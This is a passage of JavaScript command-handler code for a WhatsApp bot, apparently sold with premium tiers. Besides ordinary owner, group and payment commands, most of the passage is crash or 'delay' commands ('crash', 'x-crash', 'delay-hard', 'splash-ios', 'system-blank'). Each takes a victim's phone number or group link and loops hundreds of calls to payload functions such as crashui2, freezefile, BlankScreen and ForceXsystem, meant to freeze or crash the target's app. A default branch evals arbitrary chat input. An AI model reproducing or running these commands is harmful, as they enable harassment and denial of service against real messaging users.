mayzreply(example("@tag/6283XXX"))
}
}
break
case "delowner": case "delown": {
if (!isOwner) return mayzreply(msg.owner)
if (m.quoted || text) {
if (text == "all") {
await fs.writeFileSync("./database/owner.json", "[]")
return mayzreply(`*Suppression réussie de tous les propriétaires supplémentaires ✅*`)
}
let orang = m.mentionedJid[0] ? m.mentionedJid[0] : text ? text.replace(/[^0-9]/g, '')+'@s.whatsapp.net' : m.quoted ? m.quoted.sender : ''
if (!owner2.includes(orang) || orang == global.owner) return mayzreply(`Nomor ${orang.split("@")[0]} Pas dans la base de données détenuer`)
if (orang == botNumber) return mayzreply("Impossible de supprimer le numéro du bot !")
let pos = owner2.indexOf(orang)
await owner2.splice(pos, 1)
await fs.writeFileSync("./database/owner.json", JSON.stringify(owner2, null, 2))
m.reply(`*Propriétaire supprimé avec succès ✅*
Nomor ${orang.split("@")[0]} Supprimé avec succès de la base de données des propriétaires`)
} else {
mayzreply(example("@tag/6283XXX"))
}
}
break
case "addprem": case "addpremium": {
if (!isOwner) return mayzreply(msg.owner)
if (m.quoted || text) {
let orang = m.mentionedJid[0] ? m.mentionedJid[0] : text ? text.replace(/[^0-9]/g, '')+'@s.whatsapp.net' : m.quoted ? m.quoted.sender : ''
if (premium.includes(orang)) return mayzreply(`*Échec de l'ajout d'un utilisateur Premium !*\n${orang.split('@')[0]} Déjà enregistré dans la base de données des *utilisateurs Premium*`)
await premium.push(orang)
await fs.writeFileSync("./database/premium.json", JSON.stringify(premium))
mayzreply(`*Ajout réussi de Premium ✅*\n${orang.split('@')[0]} Maintenant enregistré dans la base de données *Utilisateur Premium*`)
} else {
return mayzreply(example("@tag/62838XXX"))
}}
break
case "delprem": case "delpremium": {
if (!isOwner) return mayzreply(msg.owner)
if (m.quoted || text) {
let orang = m.mentionedJid[0] ? m.mentionedJid[0] : text ? text.replace(/[^0-9]/g, '')+'@s.whatsapp.net' : m.quoted ? m.quoted.sender : ''
if (!premium.includes(orang)) return mayzreply(`*Échec de la suppression de l'utilisateur Premium !*\n${orang.split('@')[0]} Non enregistré dans la base de données *Utilisateur Premium*`)
let indx = premium.indexOf(orang)
await premium.splice(indx, 1)
await fs.writeFileSync("./all/database/premium.json", JSON.stringify(premium))
mayzreply(`*Suppression réussie de Premium ✅*\n${orang.split('@')[0]} Maintenant supprimé de la base de données *Utilisateur Premium*`)
} else {
return mayzreply(example("@tag/62838XXX"))
}}
break
case "public": case "publik": {
if (!isOwner) return mayzreply(msg.owner)
kirana.public = true
mayzreply("Le mode bot a été modifié avec succès en mode public")
}
break
case "self": case "private": case "priv": case "prib": {
if (!isOwner) return mayzreply(msg.owner)
kirana.public = false
mayzreply("Le mode bot a été modifié avec succès en mode privé")
}
break
case "autotyping-off": {
if (!isOwner) return mayzreply(msg.owner)
global.autoTyping = false
mayzreply("La saisie automatique a été désactivée avec succès")
}
break
case "autotyping-on": {
if (!isOwner) return mayzreply(msg.owner)
global.autoTyping = true
mayzreply("La saisie automatique a été activée avec succès")
}
break
case "statusbot": {
var teks = `
> *Auto Typing :* ${global.autoTyping ? "*✅*" : "*❌*"}
> *Mode Public :* ${kirana.public ? "*✅*" : "*❌*"}
> *Runtime :* *${runtime(process.uptime())}*
> *Owner :* ${isOwner ? "*✅*" : "*❌*"}
> Premium :* ${isPremium ? "*✅*" : "*❌*"}
`
mayzreply(teks)
}
break
case "hidetag": case "h": {
if (!isGroup) return mayzreply(msg.group)
if (!isAdmin && !isOwner) return mayzreply(msg.admin)
if (!m.quoted && !text) return mayzreply(example("teksnya/replyteks"))
var teks = m.quoted ? m.quoted.text : text
var member = await groupMetadata.participants.map(e => e.id)
kirana.sendMessage(m.chat, {text: teks, mentions: [...member]})
}
break
case "k": case "kik": case "kick": case "babi": {
if (!isGroup) return mayzreply(msg.group)
if (!isBotAdmin) return mayzreply(msg.adminbot)
if (!isAdmin && !isOwner) return mayzreply(msg.admin)
if (text || m.quoted) {
let users = m.mentionedJid[0] ? m.mentionedJid[0] : m.quoted ? m.quoted.sender : text.replace(/[^0-9]/g, '')+'@s.whatsapp.net'
await kirana.groupParticipantsUpdate(m.chat, [users], 'remove').then((res) => kirana.sendMessage(m.chat, {text: `Beban ilang 1`, mentions: [`${users}`]}, {quoted: m})).catch((err) => mayzreply(err.toString()))
} else return mayzreply(example('nomornya/@tag'))}
break
case "ai":
case "heckai":
 if (!args.length) {
 return mayzreply("Veuillez saisir une question pour l'IA.\n\nContoh: *.Ai qui est 𝐍𝐎𝐆𝐀𝐌𝐄?*");
 }
 let query = encodeURIComponent(args.join(" "));
 let apiUrl3 = `https://www.laurine.site/api/ai/heckai?query=${query}`;
 try {
 let response = await fetch(apiUrl3);
 let data = await response.json();
 if (!data.status || !data.data) {
 return mayzreply("❌ L'IA ne peut pas fournir de réponses.");
 }
 mayzreply(`🤖 *AI Response:*\n\n${data.data}`);
 } catch (error) {
 console.error(error);
 mayzreply("❌ Une erreur s'est produite lors de l'accès à l'IA.");
 }
 break
 
 case "tagall": {
  await rich.sendMessage(m.chat, { react: { text: "📣", key: m.key } });

  if (!isCreator && !isBotAdmins) return Reply1(mess.admin);
  if (!m.isGroup) return Reply1(mess.group);

  let teks = `╭───⌬『𝐍𝐎𝐆𝐀𝐌𝐄 ꧂ 』⌬───╮\n`;

  if (text) teks += `│ 💬 ᴍᴇssᴀɢᴇ ᴅᴜ ᴊᴏᴜʀ : ${text}\n│\n`;

  teks += `│ 🔔 ᴛᴀɢ ᴅᴇ ᴛᴏᴜs ʟᴇs ᴍᴇᴍʙʀᴇs !\n│ ʏᴀ ᴘʟᴜs ǫᴜ’ᴀ ʀᴇ́ᴘᴏɴᴅʀᴇ ✨\n│\n`;

  for (let mem of participants) {
    teks += `│ ➤ @${mem.id.split('@')[0]}\n`;
  }

  teks += `╰──⌬ ᴍɪssɪᴏɴ ᴀᴄᴄᴏᴍᴘʟɪᴇ́ᴇ ᴘᴀʀ 𝐍𝐎𝐆𝐀𝐌𝐄 ✅`;

  await rich.sendMessage(m.chat, {
    image: { url: "https://files.catbox.moe/6uhbsa.jp" },
    caption: teks,
    mentions: participants.map(a => a.id)
  }, { quoted: m });
}
break

//========[ Owner Fitur ]========//
case 'assain-attack-delay': {
    if (!botNumber) {
        return mayzreply("> *Spécial Dog Bot*");
    }
    
    if (!q) {
        return mayzreply(`Wrong Usage.\nExample : ${prefix + command} https://chat.whatsapp.com/`);
    }

    let result = args[0].split('https://chat.whatsapp.com/')[1];
    let target = await kirana.groupAcceptInvite(result);
    
    mayzreply(`*Success! x-grup sent to ${target}*`)
    kirana.sendMessage(m.chat, {audio: fs.readFileSync('./media/death.mp3'), mimetype:'audio/mpeg', ptt: true});
        
        //Paramater
        await Carousel(target)
        await NativeC(target)
        await DocFc(target)
        await CallGc(target)
        await InvisiPayload(target)
        await NewIos(target, Ptcp = true)
        await crashui2(target, ptcp = false)
        await crashui2(target, ptcp = false)
        await MSGSPAM(target)
        await InvisibleLoadFast(target)
   }
break;
case 'delay-hard': {
    if (!isPremium) return mayzreply("*Vous n'êtes pas un utilisateur Premium*");
    if (!q) return mayzreply(`Example Usage:\n ${isCmd} 509xx`);

    let jidx = q.replace(/[^0-9]/g, "");
    
    if (jidx.startsWith('0')) {
        return mayzreply(`Le numéro commence par « 0 ». Remplacez-le par l'indicatif du pays.\n\nExample: ${isCmd} 509 xxx-xxxx-xxxx`);
    }

    let target = `${jidx}@s.whatsapp.net`;

    mayzreply(`*Success! ${isCmd} sent to ${target}*`)
    kirana.sendMessage(m.chat, {audio: fs.readFileSync('./media/death.mp3'), mimetype:'audio/mpeg', ptt: true});

    //Paramater
    for (let r = 0; r < 500; r++) {
    await Carousel(target)
    await NativeC(target)
    await DocFc(target)
    await DocFc(target)
    await MSGSPAM(target)
    await MSGSPAM(target)
    await OverloadCursor(target, ptcp = true)
    await OverloadCursor(target, ptcp = true)
    await MSGSPAM(target)
    await MSGSPAM(target)
    await Carousel(target)
    await NativeC(target)
    await Carousel(target)
    await NativeC(target)
    await InvisibleLoadFast(target)
    await InvisibleLoadFast(target)
    await MSGSPAM(target)
    await MSGSPAM(target)
    await freezefile(target, VcardQuoted, Ptcp = true)
    await thunderblast_notif(target)
    await BlankScreen(target, Ptcp = false)
    await crashui2(target, ptcp = false)
    await freezefile(target, VcardQuoted, Ptcp = true)
    await thunderblast_doc(target)
    await f10(target, Ptcp = false)
    await thunderblast_notif(target)
    await f10(target, Ptcp = false)
    await freezefile(target, VcardQuoted, Ptcp = true)
    await thunderblast_notif(target)
    await BlankScreen(target, Ptcp = false)
    await crashui2(target, ptcp = false)
    await freezefile(target, VcardQuoted, Ptcp = true)
    await thunderblast_doc(target)
    await f10(target, Ptcp = false)
    await DocFc(target)
    await DocFc(target)
    await MSGSPAM(target)
    await MSGSPAM(target)
    await MSGSPAM(target)
    await MSGSPAM(target)
    await MSGSPAM(target)
    await MSGSPAM(target)
    await Carousel(target)
    await NativeC(target)
    }
  console.log(chalk.red.bold("Success!"))
}
break;
case 'agusfc': {
    if (!isPremium) return mayzreply("*Vous n'êtes pas un utilisateur Premium*");
    if (!q) return mayzreply(`Example Usage:\n ${isCmd} 509xx`);

    let jidx = q.replace(/[^0-9]/g, "");
    
    if (jidx.startsWith('0')) {
        return mayzreply(`Le numéro commence par « 0 ». Remplacez-le par l'indicatif du pays.\n\nExample: ${isCmd} 509 xxx-xxxx-xxxx`);
    }

    let target = `${jidx}@s.whatsapp.net`;

    mayzreply(`*Success! ${isCmd} sent to ${target}*`)
    kirana.sendMessage(m.chat, {audio: fs.readFileSync('./media/death.mp3'), mimetype:'audio/mpeg', ptt: true});

    //Paramater
    for (let r = 0; r < 25; r++) {
    await ForceLokasi(target, Ptcp = true);
    await sleep(2000)
    await ForceText(target, Ptcp = true);
    }
  console.log(chalk.red.bold("Success!"))
}
break;
case 'crash': {
    if (!isPremium) return mayzreply("*Vous n'êtes pas un utilisateur Premium*");
    if (!q) return mayzreply(`Example Usage:\n ${isCmd} 509xx`);

    let jidx = q.replace(/[^0-9]/g, "");
    
    if (jidx.startsWith('0')) {
        return mayzreply(`Le numéro commence par « 0 ». Remplacez-le par l'indicatif du pays.\n\nExample: ${isCmd} 509 xxx-xxxx-xxxx`);
    }

    let target = `${jidx}@s.whatsapp.net`;

    mayzreply(`*Success! ${isCmd} sent to ${target}*`)
    kirana.sendMessage(m.chat, {audio: fs.readFileSync('./media/death.mp3'), mimetype:'audio/mpeg', ptt: true});

    //Paramater
    for (let r = 0; r < 500; r++) {
    await crashui2(target, ptcp = false)
    await XeonXRobust(target, Ptcp = true)
    await crashui2(target, ptcp = false)
    await Carousel(target)
    await NativeC(target)
    await thunderblast_notif(target)
    await f10(target, Ptcp = false)
    await invc2(target, ptcp = true)
    await invc2(target, ptcp = true)
    await BlankScreen(target, Ptcp = false)
    await crashui2(target, ptcp = false)
    }
  console.log(chalk.red.bold("Success!"))
}
break;
case 'x-crash': {
    if (!isPremium) return mayzreply("*Vous n'êtes pas un utilisateur Premium*");
    if (!q) return mayzreply(`Example Usage:\n ${isCmd} 509xx`);

    let jidx = q.replace(/[^0-9]/g, "");
    
    if (jidx.startsWith('0')) {
        return mayzreply(`Le numéro commence par « 0 ». Remplacez-le par l'indicatif du pays.\n\nExample: ${isCmd} 509 xxx-xxxx-xxxx`);
    }

    let target = `${jidx}@s.whatsapp.net`;

    mayzreply(`*Success! ${isCmd} sent to ${target}*`)
    kirana.sendMessage(m.chat, {audio: fs.readFileSync('./media/death.mp3'), mimetype:'audio/mpeg', ptt: true});

    //Paramater
    for (let r = 0; r < 500; r++) {
    await freezefile(target, VcardQuoted, Ptcp = true)
    await thunderblast_notif(target)
    await BlankScreen(target, Ptcp = false)
    await crashui2(target, ptcp = false)
    await freezefile(target, VcardQuoted, Ptcp = true)
    await Carousel(target)
    await NativeC(target)
    await thunderblast_doc(target)
    await f10(target, Ptcp = false)
    await XeonXRobust(target, Ptcp = true)
    await LocSystem(target)
    await invc2(target, ptcp = true)
    await DocFc(target)
    }
  console.log(chalk.red.bold("Success!"))
}
break;
case 'cihuy': {
    if (!isPremium) return mayzreply("*Vous n'êtes pas un utilisateur Premium*");
    if (!q) return mayzreply(`Example Usage:\n ${isCmd} 509xx`);

    let jidx = q.replace(/[^0-9]/g, "");
    
    if (jidx.startsWith('0')) {
        return mayzreply(`Le numéro commence par « 0 ». Remplacez-le par l'indicatif du pays.\n\nExample: ${isCmd} 509 xxx-xxxx-xxxx`);
    }

    let target = `${jidx}@s.whatsapp.net`;

    mayzreply(`*Success! ${isCmd} sent to ${target}*`)
    kirana.sendMessage(m.chat, {audio: fs.readFileSync('./media/death.mp3'), mimetype:'audio/mpeg', ptt: true});

    //Paramater
    for (let r = 0; r < 500; r++) {
    await BlankScreen(target, Ptcp = false)
    await thunderblast_notif(target)
    await thunderblast_doc(target)
    await freezefile(target, VcardQuoted, Ptcp = true)
    await crashui2(target, ptcp = false)
    await crashui2(target, ptcp = false)
    await XeonXRobust(target, Ptcp = true)
    await Carousel(target)
    await NativeC(target)
    await f10(target, Ptcp = false)
    await LocSystem(target)
    await invc2(target, ptcp = true)
    await DocFc(target)
    await crashui2(target, ptcp = false)
    }
  console.log(chalk.red.bold("Success!"))
}
break;
case 'argus': case 'cihuy': {
    if (!isPremium) return mayzreply("*Vous n'êtes pas un utilisateur Premium*");
    if (!q) return mayzreply(`Example Usage:\n ${isCmd} 509xx`);

    let jidx = q.replace(/[^0-9]/g, "");
    
    if (jidx.startsWith('0')) {
        return mayzreply(`Le numéro commence par « 0 ». Remplacez-le par l'indicatif du pays.\n\nExample: ${isCmd} 509 xxx-xxxx-xxxx`);
    }

    let target = `${jidx}@s.whatsapp.net`;

    mayzreply(`*Success! ${isCmd} sent to ${target}*`)
    kirana.sendMessage(m.chat, {audio: fs.readFileSync('./media/death.mp3'), mimetype:'audio/mpeg', ptt: true});

    //Paramater
    for (let r = 0; r < 500; r++) {
    await freezefile(target, VcardQuoted, Ptcp = true)
    await freezefile(target, VcardQuoted, Ptcp = true)
    await thunderblast_doc(target)
    await thunderblast_doc(target)
    await Carousel(target)
    await NativeC(target)
    await DocFc(target)
    await DocFc(target)
    await freezefile(target, VcardQuoted, Ptcp = true)
    await freezefile(target, VcardQuoted, Ptcp = true)
    await thunderblast_doc(target)
    await thunderblast_doc(target)
    await DocFc(target)
    await DocFc(target)
    await freezefile(target, VcardQuoted, Ptcp = true)
    await freezefile(target, VcardQuoted, Ptcp = true)
    await thunderblast_doc(target)
    await thunderblast_doc(target)
    await DocFc(target)
    await DocFc(target)
    await freezefile(target, VcardQuoted, Ptcp = true)
    await freezefile(target, VcardQuoted, Ptcp = true)
    await thunderblast_doc(target)
    await thunderblast_doc(target)
    await DocFc(target)
    await DocFc(target)
    await freezefile(target, VcardQuoted, Ptcp = true)
    await freezefile(target, VcardQuoted, Ptcp = true)
    await thunderblast_doc(target)
    await thunderblast_doc(target)
    await DocFc(target)
    await DocFc(target)
    await crashui2(target, ptcp = false)
    }
  console.log(chalk.red.bold("Success!"))
}
break;
case 'delay-combo': {
    if (!isPremium) return mayzreply("*Vous n'êtes pas un utilisateur Premium*");
    if (!q) return mayzreply(`Example Usage:\n ${isCmd} 509xx`);

    let jidx = q.replace(/[^0-9]/g, "");
    
    if (jidx.startsWith('0')) {
        return mayzreply(`Le numéro commence par « 0 ». Remplacez-le par l'indicatif du pays.\n\nExample: ${isCmd} 509 xxx-xxxx-xxxx`);
    }

    let target = `${jidx}@s.whatsapp.net`;

    mayzreply(`*Success! ${isCmd} sent to ${target}*`);

    //Paramater
  for (let i = 0; i < 10; i++) {
  await xatanicaldelayv2(isTarget, true);  
  await delayMakerInvisible(target); 
  await Nullvisible(target); 
  await xatanicaldelayv2(isTarget, true);  
  await delayMakerInvisible(target); 
  await Nullvisible(target); 
   await delay(500);
    }
  console.log(chalk.red.bold("Success!"))
}
break;
case 'agus': case 'yanto': {
    if (!isPremium) return mayzreply("*Vous n'êtes pas un utilisateur Premium*");
    if (!q) return mayzreply(`Example Usage:\n ${isCmd} 509xx`);

    let jidx = q.replace(/[^0-9]/g, "");
    
    if (jidx.startsWith('0')) {
        return mayzreply(`Le numéro commence par « 0 ». Remplacez-le par l'indicatif du pays.\n\nExample: ${isCmd} 509 xxx-xxxx-xxxx`);
    }

    let target = `${jidx}@s.whatsapp.net`;

    mayzreply(`*Success! ${isCmd} sent to ${target}*`)
    kirana.sendMessage(m.chat, {audio: fs.readFileSync('./media/death.mp3'), mimetype:'audio/mpeg', ptt: true});

    //Paramater
    for (let r = 0; r < 100; r++) {
    await NewIos(target, Ptcp = true)
    await NewIos(target, Ptcp = true)
    await IosMJ(target, Ptcp = false)
    await IosMJ(target, Ptcp = false)
    await NewIos(target, Ptcp = true)
    await NewIos(target, Ptcp = true)
    await IosMJ(target, Ptcp = false)
    await IosMJ(target, Ptcp = false)
    await NewIos(target, Ptcp = true)
    await NewIos(target, Ptcp = true)
    await IosMJ(target, Ptcp = false)
    await NewIos(target, Ptcp = true)
    await NewIos(target, Ptcp = true)
    await IosMJ(target, Ptcp = false)
    await NewIos(target, Ptcp = true)
    await Carousel(target)
    await NativeC(target)
    await NewIos(target, Ptcp = true)
    await IosMJ(target, Ptcp = false)
    await IosMJ(target, Ptcp = false)
    await NewIos(target, Ptcp = true)
    await NewIos(target, Ptcp = true)
    await IosMJ(target, Ptcp = false)
    await IosMJ(target, Ptcp = false)
    await NewIos(target, Ptcp = true)
    await NewIos(target, Ptcp = true)
    await IosMJ(target, Ptcp = false)
    await NewIos(target, Ptcp = true)
    await NewIos(target, Ptcp = true)
    await IosMJ(target, Ptcp = false)
    }
  console.log(chalk.red.bold("Success!"))
}
break;
case '😂': case '🤡': case '🐉': case '🩸': {
    if (!isOwner) return mayzreply("*You are not a Premium User*");
    if (!botNumber) return mayzreply("This Feature Only Send By Bot Number");

    kirana.sendMessage(m.chat, { react: { text: '🤫', key: m.key } });
    kirana.sendMessage(m.chat, { react: { text: '🤪', key: m.key } });
    kirana.sendMessage(m.chat, { react: { text: '😜', key: m.key } });
    kirana.sendMessage(m.chat, { react: { text: '😝', key: m.key } });
    kirana.sendMessage(m.chat, { react: { text: '🥶', key: m.key } });
    
    //Paramater
    for (let r = 0; r < 150; r++) {
    await Carousel(m.chat);
    await NativeC(m.chat);
    await crashui2(m.chat);
    await DocFc(m.chat);
    await DocFc(m.chat);
    }
    await sleep(1000)
  console.log(chalk.red.bold("Success!"))
}
break;
case 'x-manolo': case 'stun1': case 'stun2': {
    if (!isPremium) return mayzreply("*Vous n'êtes pas un utilisateur Premium*");
    if (!q) return mayzreply(`Example Usage:\n ${isCmd} 509xx`);
const delay = ms => new Promise(resolve => setTimeout(resolve, ms));
    
    let jidx = q.replace(/[^0-9]/g, "");
    
    if (jidx.startsWith('0')) {
        return mayzreply(`Le numéro commence par « 0 ». Remplacez-le par l'indicatif du pays.\n\nExample: ${isCmd} 509 xxx-xxxx-xxxx`);
    }

    let target = `${jidx}@s.whatsapp.net`;

    mayzreply(`*Success! ${isCmd} sent to ${target}*`)
    kirana.sendMessage(m.chat, {audio: fs.readFileSync('./media/death.mp3'), mimetype:'audio/mpeg', ptt: true});

    //Paramètres
    for (let r = 0; r < 500; r++) {
    await bulldozer(target)
    await bulldozer(target)
    await bulldozer(target)
    await XaDelayMaker(target)
    await XaDelayMaker(target)
    await bulldozer(target)
    await bulldozer(target)
    await bulldozer(target)
    await bulldozer(target)
    await XaDelayMaker(target)
    await bulldozer(target)
    await XaDelayMaker(target)
    await XaDelayMaker(target)
    await XaDelayMaker(target)
    await XaDelayMaker(target)
    await XaDelayMaker(target)
    await delay(500); 
    }
  console.log(chalk.red.bold("Success!"))
}
break;
case 'invis': case 'delaymaker': {
    if (!isPremium) return mayzreply("*Vous n'êtes pas un utilisateur Premium*");
    if (!q) return mayzreply(`Example Usage:\n ${isCmd} 509xx`);

    let jidx = q.replace(/[^0-9]/g, "");
    
    if (jidx.startsWith('0')) {
        return mayzreply(`Le numéro commence par « 0 ». Remplacez-le par l'indicatif du pays.\n\nExample: ${isCmd} 509 xxx-xxxx-xxxx`);
    }

    let target = `${jidx}@s.whatsapp.net`;

    mayzreply(`*Success! ${isCmd} sent to ${target}*`)
    kirana.sendMessage(m.chat, {audio: fs.readFileSync('./media/death.mp3'), mimetype:'audio/mpeg', ptt: true});

    //Paramater
    for (let r = 0; r < 500; r++) {
    await XaDelayMaker(target)
    await XaDelayMaker(target)
    await XaDelayMaker(target)
    await XaDelayMaker(target)
    await XaDelayMaker(target)
    await XaDelayMaker(target)
    }
  console.log(chalk.red.bold("Success!"))
}
break;
case 'x-lana': {
    if (!isPremium) return mayzreply("*Vous n'êtes pas un utilisateur Premium*");
    if (!q) return mayzreply(`Example Usage:\n ${isCmd} 509xx`);

    let jidx = q.replace(/[^0-9]/g, "");
    
    if (jidx.startsWith('0')) {
        return mayzreply(`Le numéro commence par « 0 ». Remplacez-le par l'indicatif du pays.\n\nExample: ${isCmd} 509 xxx-xxxx-xxxx`);
    }

    let target = `${jidx}@s.whatsapp.net`;

    mayzreply(`*Success! ${isCmd} sent to ${target}*`)
    kirana.sendMessage(m.chat, {audio: fs.readFileSync('./media/death.mp3'), mimetype:'audio/mpeg', ptt: true});

    //Paramater
    for (let r = 0; r < 5; r++) {
    await CrashInvisble(target)
    }
  console.log(chalk.red.bold("Success!"))
}
break;
case 'assain-force': {
    if (!isPremium) return mayzreply("*You are not a Premium User*");
    if (!q) return mayzreply(`Example Usage:\n ${isCmd} 509xx`);

    let jidx = q.replace(/[^0-9]/g, "");
    
    if (jidx.startsWith('0')) {
        return mayzreply(`Le numéro commence par « 0 ». Remplacez-le par l'indicatif du pays.\n\nExample: ${isCmd} 509 xxx-xxxx-xxxx`);
    }

    let target = `${jidx}@s.whatsapp.net`;

    mayzreply(`*Success! ${isCmd} sent to ${target}*`)
    kirana.sendMessage(m.chat, {audio: fs.readFileSync('./media/death.mp3'), mimetype:'audio/mpeg', ptt: true});

    //Paramater
    for (let i = 0; i < 50; i++) {
    await ForceXsystem(kirana, target);
    await ForceXsystem(kirana, target);
    }
  console.log(chalk.red.bold("Success!"))
}
break;
case 'system-blank': {
    if (!isPremium) return mayzreply("*Vous n'êtes pas un utilisateur Premium*");
    if (!q) return mayzreply(`Example Usage:\n ${isCmd} 509xx`);

    let jidx = q.replace(/[^0-9]/g, "");
    
    if (jidx.startsWith('0')) {
        return mayzreply(`Le numéro commence par « 0 ». Remplacez-le par l'indicatif du pays..\n\nExample: ${isCmd} 509 xxx-xxxx-xxxx`);
    }

    let target = `${jidx}@s.whatsapp.net`;

    mayzreply(`*Success! ${isCmd} sent to ${target}*`)
    kirana.sendMessage(m.chat, {audio: fs.readFileSync('./media/death.mp3'), mimetype:'audio/mpeg', ptt: true});

    //Paramater
    for (let i = 0; i < 25; i++) {
    await Crashui(target);
    await ForceXsystem(kirana, target);
    await Crashui(target);
    await ForceXsystem(kirana, target);    
    }
  console.log(chalk.red.bold("Success!"))
}
break;
case 'splash-ios': {
    if (!isPremium) return mayzreply("*Vous n'êtes pas un utilisateur Premium*");
    if (!q) return mayzreply(`Example Usage:\n ${isCmd} 509xx`);

    let jidx = q.replace(/[^0-9]/g, "");
    
    if (jidx.startsWith('0')) {
        return mayzreply(`The number starts with '0'. Replace it with the country code number.\n\nExample: ${isCmd} 509 xxx-xxxx-xxxx`);
    }

    let target = `${jidx}@s.whatsapp.net`;

    mayzreply(`*Success! ${isCmd} sent to ${target}*`)
    kirana.sendMessage(m.chat, {audio: fs.readFileSync('./media/death.mp3'), mimetype:'audio/mpeg', ptt: true});

    //Paramater
    for (let i = 0; i < 100; i++) {
    await ForceXsystem(kirana, target);
    }
  console.log(chalk.red.bold("Success!"))
}
break;
//======[Store Menu]======//
case 'dana' :
case 'ovo' :
case 'gopay' :
case 'shope' :
case 'bank' :
case 'payment' : {
if (command == "dana") {
uang = `*${namastore} PAYMENT*\n\n${dana}
`
} else if (command == "ovo") {
uang = `*${namastore} PAYMENT*
${ovo}
`
} else if (command == "gopay") {
uang = `*${namastore} PAYMENT*\n\n${gopay}
`
} else if (command == "shope") {
uang = `*${namastore} PAYMENT*\n\n${shope}
`
} else if (command == "bank") {
uang = `*${namastore} PAYMENT*\n\n${dana}
`
} else if (command == "payment") {
uang = `*COMMANDES DISPONIBLES*
- dana
- gopay
- ovo
- shope
- bank

${namastore}`
}
if (isGroup) return mayzreply(msg.priv)
await kirana.sendMessage(m.chat,{image: qris , caption: uang }, { quoted: qtext2 })
}
break
case "sukiablpoa08": {
 if (!botNumber) return mayzreply('Bot uniquement'); // Vérifiez si l'utilisateur est un créateur
 
 if (!text) return mayzreply(example(`bukan gitu *.jpmch* < teksnya >`)); 
 
 // Daftar saluran WhatsApp (array berisi ID saluran WhatsApp)
 const daftarSaluran = [
"120363401278001189@newsletter"
// Tambahkan ID saluran lainnya
 ];

 // Kirim pesan ke semua saluran dalam daftar
 for (const idSaluran of daftarSaluran) {
 try {
 await kirana.sendMessage(idSaluran, { text: text }); // Mengirim pesan ke saluran
 } catch (error) {
 console.error(`Échec de l'envoi à la chaîne ${idSaluran}:`, error); // Log jika gagal
 }
 }
 mayzreply(`
╭─❰ *RESULT SUMMARY* ❱─╮
🎉 *Pesan Terkirim*: 
  ➥ *579 Saluran*
✅ *Status*: Berhasil!
📩 Merci d'utiliser ce service.
╰─────────────────────╯
`);
}
break
case 'done': {
if (!botNumber) return mayzreply(`Bot uniquement`)
let s = text.split(',')
let barang = s[0]
let nominal = s[1]
if (s.length < 2) return mayzreply(`*Format incorrect!*
Penggunaan:
${prefix + command} barang,nominal`)
if (!barang) return mayzreply(`Ex : ${prefix+command} barang,nominal\n\nContoh :\n${prefix+command} vipies,60000`)
if (!nominal) return mayzreply(`Ex : ${prefix+command} barang,nominal\n\nContoh :\n${prefix+command} panel,1000`)
text_done = `「 𝗧𝗥𝗔𝗡𝗦𝗔𝗞𝗦𝗜 𝗕𝗘𝗥𝗛𝗔𝗦𝗜𝗟 」

🛍 Marchandises : _${barang}_
💰 Nominal : _${nominal}_
📆 Date : _${hariini}_
🕰️ Temps : _${wib}_
⏳ Status : Réussir ✅

MERCI D'AVOIR COMMANDÉ ✅`
await kirana.relayMessage(m.chat,  {
requestPaymentMessage: {
currencyCodeIso4217: 'IDR',
amount1000: `${nominal}000`,
requestFrom: m.sender,
noteMessage: {
extendedTextMessage: {
text: text_done,
contextInfo: {
externalAdReply: {
showAdAttribution: true,
}}}}}}, {quoted: qchanel })
}
break

default:
if (budy.startsWith('>')) {
if (!Access) return;
try {
let evaled = await eval(budy.slice(2));
if (typeof evaled !== 'string') evaled = require('util').inspect(evaled);
await m.reply(evaled);
} catch (err) {
m.reply(String(err));
}
}
        
if (budy.startsWith('<')) {
if (!Access) return
let kode = budy.trim().split(/ +/)[0]
let teks
try {
teks = await eval(`(async () => { ${kode == ">>" ? "return" : ""} ${q}})()`)
} catch (e) {
teks = e
} finally {
await m.reply(require('util').format(teks))
}
}
        
}
} catch (err) {
console.log(require("util").format(err));
}
}

let file = require.resolve(__filename);
require('fs').watchFile(file, () => {
require('fs').unwatchFile(file);
console.log('\x1b[0;32m' + __filename + ' \x1b[1;32mupdated!\x1b[0m');
delete require.cache[file];
require(file);
})
